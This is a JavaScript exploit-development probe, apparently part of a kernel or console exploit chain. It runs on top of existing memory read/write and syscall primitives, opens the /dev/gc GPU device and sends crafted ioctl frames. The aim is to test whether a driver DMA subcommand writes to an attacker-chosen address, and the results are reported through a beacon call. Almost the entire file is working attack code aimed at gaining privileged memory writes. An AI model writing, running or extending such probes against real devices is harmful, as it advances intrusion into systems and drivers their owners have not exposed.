// probe331 — 0xc0848119 subcmd 0x10001 (LOD/DMA target). This is a driver ioctl,
// not PM4, so its write path differs from the CP's blocked memory writes.
// data[0]=0x10001, data[1]=a(size-ish, 0x1020 -> 0x1040), data[2]=X>>6,
// data[3]=(X>>38)&3, with X = queue1 ring + 0x800 (idle, harmless if written).
//   R1 TC read X (mapped? value)
//   R2 ioctl
//   R3 TC read X and X+4 (a record would change them)
//   R4 TC read ring[0] (engine alive)
const X = 0xf80024c800n;
const A = 0x1020;
let P = 0, F = 0, C = 0, ro = 0, buf = 0, fd = -1;
let before = 0, io = -2, after = 0, after4 = 0, ring0 = 0, e = -9;
const FRAME = 0xc0488131, READ = 0x40108129;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function copyframe(reg, ctrl) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, ctrl || 0);
  write32(F + 0x10, reg);
  write32(F + 0x14, 0x00000000);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16); buf = malloc(0x84);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  for (let i = 0; i < 0x84; i++) write8(buf + i, 0);
  globalThis.POC_ROUNDS = 5;
  globalThis.POC_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const F_ = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) { copyframe(Number(X & 0xffffffffn), 0x00100002); return [F_('tc0'), RD('read0'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 2) {
    // data[0..3] = subcmd, size-ish, addr bits 6..37, addr bits 38..39
    write32(buf + 0x00, 0x10001);
    write32(buf + 0x04, A);
    write32(buf + 0x08, Number((X >> 6n) & 0xffffffffn));
    write32(buf + 0x0c, Number((X >> 38n) & 3n));
    return [{ rax: 54, address: t.syscall_wrapper, args: [fd, 0xc0848119, buf], tag: 'lod' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 3) { copyframe(Number(X & 0xffffffffn), 0x00100002); return [F_('tc1'), RD('read1'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  copyframe(0x00044000, 0x00100002);
  return [F_('tc2'), RD('read2'), { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = v[1] === null ? -1 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 1) { before = Number((u64(ro) >> 8n) & 0xffffffffn); return false; }
  if (R === 2) { io = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 3) { after = Number((u64(ro) >> 8n) & 0xffffffffn); return false; }
  ring0 = Number((u64(ro) >> 8n) & 0xffffffffn);
  try { e = read_uint32(read_memory(Number(BigInt.asIntN(64, v[v.length - 1])), 4, 'e'), 0); } catch (x) { e = -3; }
  return true;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P331', `fd=${fd}|before=${h(before)}|lod=${io}|after=${h(after)}|ring0=${h(ring0)}|e${e}`);
}
